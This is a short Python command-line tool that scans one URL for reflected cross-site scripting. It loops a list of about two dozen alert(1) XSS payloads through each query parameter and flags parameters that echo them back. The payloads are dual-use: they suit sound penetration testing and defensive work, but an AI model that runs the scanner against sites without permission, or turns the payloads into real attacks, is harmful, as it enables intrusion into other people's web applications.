import requests
import sys
import json
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

PAYLOADS = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '" onfocus=alert(1) autofocus',
    'javascript:alert(1)',
    '\' - alert(1) - \'',
    '<body onload=alert(1)>',
    '<input onfocus=alert(1) autofocus>',
    '"><script>alert(1)</script>',
    '<<script>alert(1)</script>',
    '<script>alert(1);//<script>',
    '<script>alert(1)</script>',
    '<ScRiPt>alert(1)</ScRiPt>',
    '%3Cscript%3Ealert(1)%3C/script%3E',
    '<img src="x" onerror="alert(1)">',
    '<img src=x onerror=alert(1)>',
    '<svg/onload=alert(1)>',
    '1;alert(1)//',
    '1<-->"><script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    ';alert(1);',
    '1" onmouseover="alert(1)',
    '1 onmouseover=alert(1)',
]

TIMEOUT = 10


def get_params_from_url(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if params:
        return params, parsed
    parsed = parsed._replace(query='q=test')
    return {'q': ['test']}, parsed


def inject_payload(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    new_url = urlunparse(parsed._replace(query=new_query))
    return new_url


def test_payload(url, param, payload):
    test_url = inject_payload(url, param, payload)
    try:
        r = requests.get(test_url, timeout=TIMEOUT, allow_redirects=False)
        if payload.lower() in r.text.lower():
            return True, r.status_code
        return False, r.status_code
    except requests.exceptions.RequestException:
        return None, None


def scan_url(url):
    print('=' * 60)
    print('XSS VULNERABILITY SCANNER')
    print('=' * 60)
    print(f'Target: {url}')
    print()

    params, _ = get_params_from_url(url)
    results = {'url': url, 'confirmed': [], 'potential': [], 'error': None}

    for param in params:
        print(f'[*] Testing parameter: {param}')
        for payload in PAYLOADS:
            confirmed, status = test_payload(url, param, payload)
            if confirmed is True:
                print(f'  [+] CONFIRMED XSS via \'{param}\' with payload: {payload[:60]}')
                results['confirmed'].append({'parameter': param, 'payload': payload, 'status': status})
            elif confirmed is None:
                print(f'  [!] Error testing \'{param}\' with payload: {payload[:40]}')
                results['error'] = 'Some requests failed'

    print()
    if results['confirmed']:
        print(f'[+] Found {len(results["confirmed"])} confirmed XSS vulnerabilities')
    else:
        print('[-] No confirmed XSS vulnerabilities found')

    print()
    print('=' * 60)
    print(json.dumps(results, indent=2))
    print('=' * 60)

    return results


def main():
    if len(sys.argv) < 2:
        print('Usage: python xss_scanner.py <url>')
        sys.exit(1)
    url = sys.argv[1]
    scan_url(url)


if __name__ == '__main__':
    main()
